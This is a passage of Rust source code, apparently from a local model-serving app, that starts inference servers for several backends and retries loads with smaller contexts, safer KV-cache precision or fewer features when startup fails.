                        // Unloaded or app shutting down while starting: never retry with fallbacks.
                        Err(_) if !still_active() => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(anyhow::anyhow!("{} was unloaded while it loaded", model.model.name));
                        }
                        // Hybrid/mixed-cache MLX models (such as Qwen4's CacheList) may reject `--kv-bits 8`
                        // even when the HTTP thread stays alive after the generation thread dies; fall back to 16-bit if it fits.
                        Err(e)
                            if config.kv != KvType::F16
                                && !e.to_string().contains("does not support model architecture") =>
                        {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            let mut models = self.models.lock().unwrap();
                            let Some(f16) = self.fit_beside_with(&models, &model.model, id, KvType::F16) else {
                                break Err(e.context(format!(
                                    "{} needs a 16-bit context cache here, which doesn't fit beside the loaded models",
                                    model.model.name
                                )));
                            };
                            tracing::warn!(
                                "{}: {e:#}; retrying MLX without quantized KV cache at {}k context",
                                model.alias,
                                f16.context / 1024
                            );
                            fit = f16;
                            if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                (m.memory, m.ram) = (fit.required, fit.required);
                            }
                            drop(models);
                            config.kv = fit.kv;
                            config.context = fit.context;
                            config.port = runtime::free_port()?;
                        }
                        Err(e) => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(e.context(format!("see {}", log_file.display())));
                        }
                    }
                }
            } else if is_splash {
                let (splash_rt, auto_installed) = match existing_splash_runtime {
                    Some(rt) => (rt, false),
                    None => {
                        let rt = splash::install_managed_runtime_with_progress(&self.paths, |frac, stage| {
                            let mapped = (frac * 0.45).clamp(0.02, 0.45);
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(mapped),
                                    stage: Some(stage.to_string()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: mapped,
                                stage: stage.to_string(),
                            });
                        })
                        .await?;
                        self.bus.emit(AppEvent::Discovery);
                        (rt, true)
                    }
                };
                if !still_active() {
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let draft_dir = model
                    .splash_draft_dir()
                    .filter(|d| d.is_dir())
                    .context("Splash model is missing its local DFlash 2 draft directory; re-download the model")?;
                let cache_dir = save_conversations_pref
                    .then(|| self.paths.splash_prefix_cache().join(&file_key));
                let arch = if !model.model.arch.is_empty() {
                    model.model.arch.clone()
                } else {
                    curated.map(|m| m.arch.clone()).unwrap_or_default()
                };
                let sampling = self.effective_sampling_for_model(
                    id,
                    curated.and_then(|m| m.sampling).or(model.model.sampling),
                );
                let reasoning_budget = curated
                    .and_then(|m| m.reasoning_budget)
                    .or(model.model.reasoning_budget);
                let mut current_fit = fit;
                let mut strict_thinking = true;
                let mut gpu_share = self.thermal_mode().splash_gpu_share();
                let mut stripped_optional_flags = false;
                let mut attempts = 0usize;
                loop {
                    attempts += 1;
                    let remaining_budget = {
                        let models = self.models.lock().unwrap();
                        self.remaining_hardware(&models, id)
                            .map(|h| h.model_budget)
                            .unwrap_or_else(|| self.model_hardware().model_budget)
                    };
                    let max_memory = current_fit
                        .required
                        .max(remaining_budget / 2)
                        .min(remaining_budget);
                    if current_fit.ssd_offload_bytes > 0 {
                        tracing::info!(
                            "{}: using Splash SSD expert streaming (~{:.1} GiB streamed from SSD, --max-memory {:.1} GiB)",
                            model.alias,
                            current_fit.ssd_offload_bytes as f64 / (1u64 << 30) as f64,
                            max_memory as f64 / (1u64 << 30) as f64
                        );
                    }
                    let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
                    let config = SplashServerConfig {
                        binary: splash_rt.path.clone(),
                        model_repo: model.model.repo.clone(),
                        arch: arch.clone(),
                        model_dir: entry.clone(),
                        draft_dir: draft_dir.clone(),
                        mmproj_path: mmproj_path.clone(),
                        alias: model.alias.clone(),
                        context: current_fit.context,
                        max_memory,
                        port: runtime::free_port()?,
                        api_key_file: ephemeral_key.path().to_path_buf(),
                        log_file: log_file.clone(),
                        data_dir: self.paths.splash_data_dir(),
                        cache_dir: cache_dir.clone(),
                        sampling,
                        reasoning_budget,
                        kv: current_fit.kv,
                        strict_thinking,
                        gpu_share,
                    };
                    let mut server = SplashServer::start(config.clone())
                        .await?
                        .with_ephemeral_key_file(ephemeral_key);
                    if let Some(pid) = server.pid() {
                        self.loading_pids.lock().unwrap().insert(load_id, pid);
                        self.remember_pid_port(&file_key, pid, Some(config.port));
                    }
                    if !still_active() {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    match server
                        .wait_ready_with_progress(LOAD_TIMEOUT, |p| {
                            let fraction = if auto_installed {
                                (0.46 + p.fraction * 0.53).min(0.99)
                            } else {
                                p.fraction
                            };
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(fraction),
                                    stage: Some(p.stage.clone()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: fraction,
                                stage: p.stage,
                            });
                        })
                        .await
                    {
                        Ok(()) => {
                            fit = current_fit;
                            let vision_enabled = if config.mmproj_path.is_some() {
                                true
                            } else if config.model_dir.is_dir() {
                                mlx::evaluate_local_dir(&config.model_dir, &model.model.repo)
                                    .map(|info| info.config.has_vision)
                                    .unwrap_or(false)
                            } else {
                                false
                            };
                            break anyhow::Ok((ModelServer::Splash(server), vision_enabled));
                        }
                        Err(_) if !still_active() => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(anyhow::anyhow!(
                                "{} was unloaded while it loaded",
                                model.model.name
                            ));
                        }
                        Err(e) => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            let err_text = format!("{e:#}");
                            if attempts < 6
                                && !stripped_optional_flags
                                && (strict_thinking || gpu_share.is_some())
                                && splash::looks_like_unknown_flag(&err_text)
                            {
                                tracing::warn!(
                                    "{}: Splash binary rejected optional 1.8+ flags ({e:#}); retrying without --strict-thinking / --gpu-share",
                                    model.alias
                                );
                                strict_thinking = false;
                                gpu_share = None;
                                stripped_optional_flags = true;
                                continue;
                            }
                            let lower_err = err_text.to_ascii_lowercase();
                            let looks_like_mem_or_ctx = splash::parse_max_context_hint(&err_text)
                                .is_some()
                                || lower_err.contains("max-context")
                                || lower_err.contains("insufficient memory")
                                || lower_err.contains("not enough free memory")
                                || lower_err.contains("memory plan")
                                || lower_err.contains("too large");
                            if attempts < 6 && looks_like_mem_or_ctx {
                                let hint_ctx = splash::parse_max_context_hint(&err_text);
                                let next_ctx = superviser_core::catalog::EXTENDED_CONTEXTS
                                    .iter()
                                    .copied()
                                    .find(|&c| {
                                        c < current_fit.context
                                            && hint_ctx.is_none_or(|h| c <= h)
                                    });
                                if let Some(smaller_ctx) = next_ctx {
                                    let mut models = self.models.lock().unwrap();
                                    let rem_budget = self
                                        .remaining_hardware(&models, id)
                                        .map(|h| h.model_budget)
                                        .unwrap_or_else(|| self.model_hardware().model_budget);
                                    if let Some(next_fit) = model.model.fit_with_tiers(
                                        rem_budget,
                                        current_fit.kv,
                                        &[smaller_ctx],
                                    ) {
                                        if let Some(m) = models
                                            .iter_mut()
                                            .find(|m| m.id == id && m.load_id == load_id)
                                        {
                                            m.memory = next_fit.required;
                                            m.ram = next_fit.required;
                                        }
                                        drop(models);
                                        tracing::warn!(
                                            "{}: Splash rejected {} context ({e:#}); retrying at {}",
                                            model.alias,
                                            format_context(current_fit.context),
                                            format_context(next_fit.context)
                                        );
                                        current_fit = next_fit;
                                        continue;
                                    }
                                }
                            }
                            if attempts < 6
                                && let Some(safer_kv) = current_fit.kv.safer_fallback()
                            {
                                let mut models = self.models.lock().unwrap();
                                if let Some(next_fit) =
                                    self.fit_beside_with(&models, &model.model, id, safer_kv)
                                {
                                    if let Some(m) = models
                                        .iter_mut()
                                        .find(|m| m.id == id && m.load_id == load_id)
                                    {
                                        m.memory = next_fit.required;
                                        m.ram = next_fit.required;
                                    }
                                    drop(models);
                                    tracing::warn!(
                                        "{}: Splash load failed with {} KV ({e:#}); retrying with {} KV at {}",
                                        model.alias,
                                        current_fit.kv.short_label(),
                                        safer_kv.short_label(),
                                        format_context(next_fit.context)
                                    );
                                    current_fit = next_fit;
                                    continue;
                                }
                            }
                            break Err(e.context(format!("see {}", log_file.display())));
                        }
                    }
                }
            } else if is_moeshift {
                let (moeshift_rt, auto_installed) = match existing_moeshift_runtime {
                    Some(rt) => (rt, false),
                    None => {
                        let rt = moeshift::install_managed_runtime_with_progress(&self.paths, |frac, stage| {
                            let mapped = (frac * 0.35).clamp(0.02, 0.35);
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(mapped),
                                    stage: Some(stage.to_string()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: mapped,
                                stage: stage.to_string(),
                            });
                        })
                        .await?;
                        self.bus.emit(AppEvent::Discovery);
                        (rt, true)
                    }
                };
                if !still_active() {
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let experts_dir = model
                    .moeshift_experts_dir()
                    .context("MoEShift model has no experts directory")?;
                let extract_cancel = Arc::new(AtomicBool::new(false));
                let extract_start = if auto_installed { 0.36f32 } else { 0.05f32 };
                let extract_end = 0.72f32;
                let (prog_tx, mut prog_rx) = tokio::sync::mpsc::unbounded_channel::<(usize, usize)>();
                let mut extract_handle = tokio::spawn({
                    let entry = entry.clone();
                    let experts_dir = experts_dir.clone();
                    let cancel = extract_cancel.clone();
                    async move {
                        moeshift::ensure_experts_prepared(entry, experts_dir, cancel, move |done, total| {
                            let _ = prog_tx.send((done, total));
                        })
                        .await
                    }
                });
                let prepared = loop {
                    tokio::select! {
                        res = &mut extract_handle => {
                            break res.context("MoEShift expert preparation task panicked")??;
                        }
                        Some((done, total)) = prog_rx.recv() => {
                            if !still_active() {
                                extract_cancel.store(true, Ordering::Relaxed);
                            } else {
                                let pct = if total > 0 { done as f32 / total as f32 } else { 1.0 };
                                let frac = (extract_start + pct * (extract_end - extract_start))
                                    .clamp(extract_start, extract_end);
                                let stage = format!(
                                    "Preparing SSD experts ({done}/{total} layers, first time only)…"
                                );
                                if let Some(m) = self
                                    .models
                                    .lock()
                                    .unwrap()
                                    .iter_mut()
                                    .find(|m| m.id == id && m.load_id == load_id)
                                {
                                    m.state = LoadState::Loading {
                                        progress: Some(frac),
                                        stage: Some(stage.clone()),
                                    };
                                }
                                self.bus.emit(AppEvent::LoadProgress {
                                    model: id.to_string(),
                                    name: model.model.name.clone(),
                                    progress: frac,
                                    stage,
                                });
                            }
                        }
                        _ = tokio::time::sleep(Duration::from_millis(250)) => {
                            if !still_active() {
                                extract_cancel.store(true, Ordering::Relaxed);
                            }
                        }
                    }
                };
                if !still_active() {
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
                let tuning = superviser_core::moeshift::manifest_runtime_tuning(&experts_dir);
                let config = MoeshiftServerConfig {
                    binary: moeshift_rt.path,
                    model_path: entry.clone(),
                    experts_dir,
                    mmproj_path: mmproj_path.clone(),
                    alias: model.alias.clone(),
                    context: fit.context,
                    port: runtime::free_port()?,
                    api_key_file: ephemeral_key.path().to_path_buf(),
                    log_file: log_file.clone(),
                    prompt_cache,
                    sampling: self.effective_sampling_for_model(id, curated.and_then(|m| m.sampling)),
                    kv: fit.kv,
                    selective_mmap: tuning.selective_mmap,
                    prefill_bank: tuning.prefill_bank,
                    prefetch_read: tuning.prefetch_read,
                    protected_slots: tuning.protected_slots,
                    threads: tuning.threads,
                };
                let mut server = MoeshiftServer::start(config.clone())
                    .await?
                    .with_ephemeral_key_file(ephemeral_key);
                if let Some(pid) = server.pid() {
                    self.loading_pids.lock().unwrap().insert(load_id, pid);
                    self.remember_pid_port(&file_key, pid, Some(config.port));
                }
                if !still_active() {
                    self.loading_pids.lock().unwrap().remove(&load_id);
                    clear_pid_if_owned();
                    server.stop().await;
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let load_floor = if prepared {
                    0.73f32
                } else if auto_installed {
                    0.36f32
                } else {
                    0.0f32
                };
                match server
                    .wait_ready_with_progress(LOAD_TIMEOUT, |p| {
                        let fraction = (load_floor + p.fraction * (0.99 - load_floor)).min(0.99);
                        if let Some(m) = self
                            .models
                            .lock()
                            .unwrap()
                            .iter_mut()
                            .find(|m| m.id == id && m.load_id == load_id)
                        {
                            m.state = LoadState::Loading {
                                progress: Some(fraction),
                                stage: Some(p.stage.clone()),
                            };
                        }
                        self.bus.emit(AppEvent::LoadProgress {
                            model: id.to_string(),
                            name: model.model.name.clone(),
                            progress: fraction,
                            stage: p.stage,
                        });
                    })
                    .await
                {
                    Ok(()) => {
                        let vision_enabled = config.mmproj_path.is_some();
                        anyhow::Ok((ModelServer::Moeshift(server), vision_enabled))
                    }
                    Err(_) if !still_active() => {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        Err(anyhow::anyhow!("{} was unloaded while it loaded", model.model.name))
                    }
                    Err(e) => {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        Err(e.context(format!("see {}", log_file.display())))
                    }
                }
            } else if is_basalt {
                let (basalt_rt, auto_installed) = match existing_basalt_runtime {
                    Some(rt) => (rt, false),
                    None => {
                        let rt = basalt::install_managed_runtime_with_progress(&self.paths, |frac, stage| {
                            let mapped = (frac * 0.45).clamp(0.02, 0.45);
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(mapped),
                                    stage: Some(stage.to_string()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: mapped,
                                stage: stage.to_string(),
                            });
                        })
                        .await?;
                        self.bus.emit(AppEvent::Discovery);
                        (rt, true)
                    }
                };
                if !still_active() {
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let cache_dir = save_conversations_pref
                    .then(|| self.paths.basalt_cache_dir().join(&file_key));
                let has_vision = model.model.basalt_has_vision
                    || basalt::read_local_file(&entry).is_ok_and(|bi| bi.has_vision);
                let arch = if !model.model.arch.is_empty() {
                    model.model.arch.clone()
                } else {
                    basalt::read_local_file(&entry)
                        .map(|bi| bi.arch)
                        .unwrap_or_default()
                };
                let mut current_fit = fit;
                loop {
                    let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
                    let config = BasaltServerConfig {
                        binary: basalt_rt.path.clone(),
                        model_path: entry.clone(),
                        arch: arch.clone(),
                        alias: model.alias.clone(),
                        context: current_fit.context,
                        port: runtime::free_port()?,
                        api_key_file: ephemeral_key.path().to_path_buf(),
                        log_file: log_file.clone(),
                        run_dir: self.paths.run(),
                        cache_dir: cache_dir.clone(),
                        sampling: self.effective_sampling_for_model(
                            id,
                            curated.and_then(|m| m.sampling).or(model.model.sampling),
                        ),
                        reasoning_budget: curated
                            .and_then(|m| m.reasoning_budget)
                            .or(model.model.reasoning_budget),
                        kv: current_fit.kv,
                        has_vision,
                    };
                    let mut server = BasaltServer::start(config.clone())
                        .await?
                        .with_ephemeral_key_file(ephemeral_key);
                    if let Some(pid) = server.pid() {
                        self.loading_pids.lock().unwrap().insert(load_id, pid);
                        self.remember_pid_port(&file_key, pid, Some(config.port));
                    }
                    if !still_active() {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    match server
                        .wait_ready_with_progress(LOAD_TIMEOUT, |p| {
                            let fraction = if auto_installed {
                                (0.46 + p.fraction * 0.53).min(0.99)
                            } else {
                                p.fraction
                            };
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(fraction),
                                    stage: Some(p.stage.clone()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: fraction,
                                stage: p.stage,
                            });
                        })
                        .await
                    {
                        Ok(()) => {
                            fit = current_fit;
                            break anyhow::Ok((ModelServer::Basalt(server), has_vision));
                        }
                        Err(_) if !still_active() => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(anyhow::anyhow!("{} was unloaded while it loaded", model.model.name));
                        }
                        Err(e) => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            if let Some(safer_kv) = current_fit.kv.safer_fallback() {
                                let mut models = self.models.lock().unwrap();
                                if let Some(next_fit) =
                                    self.fit_beside_with(&models, &model.model, id, safer_kv)
                                {
                                    let hw_now = self.model_hardware();
                                    let next_ram = hw_now
                                        .host_ram_for(next_fit.required, next_fit.ram_only_bytes());
                                    if let Some(m) =
                                        models.iter_mut().find(|m| m.id == id && m.load_id == load_id)
                                    {
                                        m.memory = next_fit.required;
                                        m.ram_offload_bytes = next_fit.ram_offload_bytes;
                                        m.ram = next_ram;
                                    }
                                    drop(models);
                                    tracing::warn!(
                                        "{}: Basalt load failed with {} KV ({e:#}); retrying with {} KV at {}",
                                        model.alias,
                                        current_fit.kv.short_label(),
                                        safer_kv.short_label(),
                                        format_context(next_fit.context)
                                    );
                                    current_fit = next_fit;
                                    continue;
                                }
                            }
                            break Err(e.context(format!("see {}", log_file.display())));
                        }
                    }
                }
            } else {
                let binary = llama_binary.unwrap();
                if let Some(mmproj) = &mmproj_path {
                    tracing::info!("{}: using companion vision projector {}", model.alias, mmproj.display());
                }
                if let Some(engram) = &companion_engram {
                    tracing::info!(
                        "{}: using companion Engram table {} ({:.1} GB, {})",
                        model.alias,
                        engram.path.display(),
                        engram.size as f64 / 1e9,
                        engram.label.as_deref().unwrap_or("PLE")
                    );
                }
                if let Some(engram_label) = initial_lazy_engram.label() {
                    tracing::info!(
                        "{}: split Engram shard ({:.1} GB) using {engram_label}",
                        model.alias,
                        effective_engram_bytes as f64 / 1e9
                    );
                }
                let mut spec_failed = false;
                let mut spec_downgraded = false;
                let mut kv_forced_ram = false;
                let tight_vram = fit.kv_in_ram
                    && self
                        .model_hardware()
                        .model_budget
                        .saturating_sub(fit.required)
                        < 2 * (1u64 << 30);
                let low_mem_ubatch = ((self.hardware.total_memory > 0
                    && self.hardware.total_memory <= 16 * (1u64 << 30))
                    || tight_vram)
                    .then_some(256);
                let initial_moe_offload = if fit.ram_offload_bytes > 0 {
                    tracing::info!(
                        "{}: using hybrid VRAM + RAM MoE offloading (~{:.1} GiB overflow experts in host RAM; speed will be reduced compared to all-VRAM)",
                        model.alias,
                        fit.ram_offload_bytes as f64 / (1u64 << 30) as f64
                    );
                    runtime::MoeOffload::AutoFit
                } else {
                    runtime::MoeOffload::None
                };
                let is_dory2 = model.model.arch.eq_ignore_ascii_case("dory2");
                let override_kv = if is_dory2 {
                    self.model_run_config(id).dory2_override_kv()
                } else {
                    Vec::new()
                };
                let mut config = ServerConfig {
                    binary,
                    model_path: entry.clone(),
                    mmproj_path,
                    ple_path,
                    alias: model.alias.clone(),
                    context: fit.context,
                    port: runtime::free_port()?,
                    api_key_file: self.paths.upstream_api_key(),
                    log_file: log_file.clone(),
                    prompt_cache,
                    decision: false,
                    sampling: self.effective_sampling_for_model(id, curated.and_then(|m| m.sampling)),
                    reasoning_budget: curated.and_then(|m| m.reasoning_budget),
                    speculative: initial_speculative,
                    lazy_engram: initial_lazy_engram,
                    kv: fit.kv,
                    kv_in_ram: fit.kv_in_ram,
                    moe_offload: initial_moe_offload,
                    thermal_mode: self.thermal_mode(),
                    ubatch_size: low_mem_ubatch,
                    no_context_shift: is_dory2,
                    override_kv,
                    parallel: initial_parallel,
                    kv_unified: initial_parallel > 1,
                    slot_dir: slot_dir.clone(),
                };
                loop {
                    if !still_active() {
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
                    let mut attempt_cfg = config.clone();
                    attempt_cfg.api_key_file = ephemeral_key.path().to_path_buf();
                    let mut server = LlamaServer::start(attempt_cfg)
                        .await?
                        .with_ephemeral_key_file(ephemeral_key);
                    if let Some(pid) = server.pid() {
                        self.loading_pids.lock().unwrap().insert(load_id, pid);
                        self.remember_pid_port(&file_key, pid, Some(config.port));
                    }
                    if !still_active() {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    match server
                        .wait_ready_with_progress(LOAD_TIMEOUT, |p| {
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(p.fraction),
                                    stage: Some(p.stage.clone()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: p.fraction,
                                stage: p.stage,
                            });
                        })
                        .await
                    {
                        Ok(()) => {
                            let active_spec = config.speculative.label();
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.speculative = active_spec.clone();
                            }
                            if let Some(spec) = active_spec {
                                tracing::info!("{}: active speculative decoding: {spec}", model.alias);
                            }
                            let vision_enabled = config.mmproj_path.is_some();
                            break anyhow::Ok((ModelServer::Llama(server), vision_enabled));
                        }
                        // Unloaded or app shutting down while starting: never retry with fallbacks.
                        Err(_) if !still_active() => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(anyhow::anyhow!("{} was unloaded while it loaded", model.model.name));
                        }
                        Err(e) if !server.is_running() => {
                            let log_path = log_file.clone();
                            let log_text = tokio::task::spawn_blocking(move || {
                                use std::io::{Read, Seek, SeekFrom};
                                const MAX_TAIL: u64 = 64 * 1024;
                                let Ok(mut f) = std::fs::File::open(&log_path) else {
                                    return String::new();
                                };
                                let len = f.metadata().map(|m| m.len()).unwrap_or(0);
                                if len > MAX_TAIL {
                                    let _ = f.seek(SeekFrom::End(-(MAX_TAIL as i64)));
                                }
                                let mut buf = Vec::with_capacity(len.min(MAX_TAIL) as usize);
                                let _ = f.take(MAX_TAIL).read_to_end(&mut buf);
                                String::from_utf8_lossy(&buf).into_owned()
                            })
                            .await
                            .unwrap_or_default();
                            let log_lower = log_text.to_ascii_lowercase();
                            if log_lower.contains("unknown model architecture") {
                                self.loading_pids.lock().unwrap().remove(&load_id);
                                clear_pid_if_owned();
                                if model.model.arch.eq_ignore_ascii_case("dory2")
                                    || log_lower.contains("'dory2'")
                                {
                                    break Err(e.context(
                                        "Dory 2.0 (architecture 'dory2') requires a llama-server build with ggml-org/llama.cpp#32766 (set SUPERVISER_LLAMA_SERVER until merged upstream)",
                                    ));
                                }
                                break Err(e.context(format!("see {}", log_file.display())));
                            }
                            if config.moe_offload == runtime::MoeOffload::AutoFit
                                && (log_lower.contains("invalid argument: --fit")
                                    || log_lower.contains("unknown argument: --fit")
                                    || log_lower.contains("invalid argument: --fit-ctx"))
                            {
                                self.loading_pids.lock().unwrap().remove(&load_id);
                                clear_pid_if_owned();
                                tracing::warn!(
                                    "{}: llama-server does not support --fit; retrying hybrid MoE offload with --cpu-moe",
                                    model.alias
                                );
                                config.moe_offload = runtime::MoeOffload::AllExpertsInRam;
                                config.port = runtime::free_port()?;
                                continue;
                            }
                            let hint = classify_gguf_startup_failure(&log_text);
                            let can_offload_kv_to_ram = !config.kv_in_ram
                                && self.kv_offload_policy() != KvOffloadPolicy::GpuOnly
                                && self.hardware.has_discrete_gpu()
                                && {
                                    let models = self.models.lock().unwrap();
                                    self.fit_beside_kv_in_ram(&models, &model.model, id, config.kv)
                                        .is_some()
                                };
                            let action = choose_gguf_retry_action(
                                hint,
                                GgufRetryCaps {
                                    can_reduce_parallel: config.parallel > 1,
                                    can_kv_f16: config.kv != KvType::F16,
                                    can_offload_kv_to_ram,
                                    has_mmproj: config.mmproj_path.is_some(),
                                    has_ple: config.ple_path.is_some(),
                                    can_downgrade_engram: config.lazy_engram.downgrade().is_some(),
                                    can_downgrade_spec: config.speculative.downgrade().is_some(),
                                },
                            );
                            match action {
                                GgufRetryAction::SingleSlot => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    tracing::warn!(
                                        "{}: {e:#}; retrying with single inference slot (--parallel 1)",
                                        model.alias
                                    );
                                    config.parallel = 1;
                                    config.kv_unified = false;
                                    {
                                        let (_, unloading_ram) = self.unloading_used(id);
                                        let mut models = self.models.lock().unwrap_or_else(|e| e.into_inner());
                                        if parallel_reserve > 0 {
                                            parallel_reserve = 0;
                                            let (_, ram_used) = Self::used(&models, id);
                                            let ram_used = ram_used.saturating_add(unloading_ram);
                                            let hw = self.model_hardware();
                                            let base_mem = fit
                                                .required
                                                .saturating_add(mmproj_reserve)
                                                .saturating_add(draft_reserve);
                                            let base_host_ram = hw.host_ram_for(base_mem, fit.ram_only_bytes());
                                            let extra_ram = hw.host_ram_for(
                                                mmproj_reserve.saturating_add(draft_reserve),
                                                engram_ram_reserve,
                                            );
                                            prompt_cache = model.model.prompt_cache_for_hardware(
                                                &fit,
                                                &hw,
                                                hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                                            );
                                            config.prompt_cache = prompt_cache;
                                            if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                                m.memory = base_mem;
                                                m.ram = base_host_ram
                                                    .saturating_add(engram_ram_reserve)
                                                    .saturating_add(prompt_cache);
                                                m.parallel = 1;
                                            }
                                        } else if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                            m.parallel = 1;
                                        }
                                    }
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::KvF16 => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    let mut models = self.models.lock().unwrap();
                                    // Step up to the next safer KV precision (`Q8K4V -> Q8 -> F16`).
                                    // If KV was already forced to host RAM after a GPU OOM, keep it in RAM.
                                    let fit_for_kv = |kv: KvType| {
                                        if kv_forced_ram {
                                            self.fit_beside_kv_in_ram(&models, &model.model, id, kv)
                                        } else {
                                            self.fit_beside_with(&models, &model.model, id, kv)
                                        }
                                    };
                                    let next_fit = match config.kv.safer_fallback() {
                                        Some(KvType::Q8) => {
                                            fit_for_kv(KvType::Q8).or_else(|| fit_for_kv(KvType::F16))
                                        }
                                        Some(KvType::F16) => fit_for_kv(KvType::F16),
                                        _ => None,
                                    };
                                    let Some(safer) = next_fit else {
                                        break Err(e.context(format!(
                                            "{} needs a higher-precision context cache here, which doesn't fit beside the loaded models",
                                            model.model.name
                                        )));
                                    };
                                    tracing::warn!(
                                        "{}: {e:#}; loading it again with {} KV cache{} at {} context",
                                        model.alias,
                                        safer.kv.short_label(),
                                        if safer.kv_in_ram { " in RAM" } else { "" },
                                        format_context(safer.context)
                                    );
                                    let (gpu_used, ram_used) = Self::used(&models, id);
                                    let (unloading_gpu, unloading_ram) = self.unloading_used(id);
                                    let gpu_used = gpu_used.saturating_add(unloading_gpu);
                                    let ram_used = ram_used.saturating_add(unloading_ram);
                                    let hw = self.model_hardware();
                                    fit = safer;
                                    if mmproj_reserve > 0
                                        && gpu_used
                                            .saturating_add(fit.required)
                                            .saturating_add(mmproj_reserve)
                                            > hw.model_budget
                                    {
                                        tracing::warn!(
                                            "{}: dropping companion vision projector on {} KV fallback to stay within memory budget",
                                            model.alias,
                                            fit.kv.short_label()
                                        );
                                        config.mmproj_path = None;
                                        mmproj_reserve = 0;
                                    }
                                    let spare_gpu = hw.model_budget.saturating_sub(
                                        gpu_used.saturating_add(fit.required).saturating_add(mmproj_reserve),
                                    );
                                    let (speculative, new_draft_reserve) = if spec_failed {
                                        (Speculative::None, 0)
                                    } else if spec_downgraded {
                                        match &config.speculative {
                                            Speculative::Draft { model_path: Some(_), .. }
                                                if draft_reserve > spare_gpu =>
                                            {
                                                (Speculative::Ngram, 0)
                                            }
                                            other => (other.clone(), draft_reserve),
                                        }
                                    } else {
                                        runtime::detect_speculative(&entry, spare_gpu, spec_n_max)
                                    };
                                    draft_reserve = new_draft_reserve;
                                    let base_model_memory = fit
                                        .required
                                        .saturating_add(mmproj_reserve)
                                        .saturating_add(draft_reserve);
                                    let base_host_ram = hw.host_ram_for(base_model_memory, fit.ram_only_bytes());
                                    if engram_ram_reserve > 0
                                        && ram_used
                                            .saturating_add(base_host_ram)
                                            .saturating_add(engram_ram_reserve)
                                            > hw.ram_budget
                                    {
                                        tracing::warn!(
                                            "{}: switching Engram shard to lazy SSD streaming to stay within host RAM budget on {} KV fallback",
                                            model.alias,
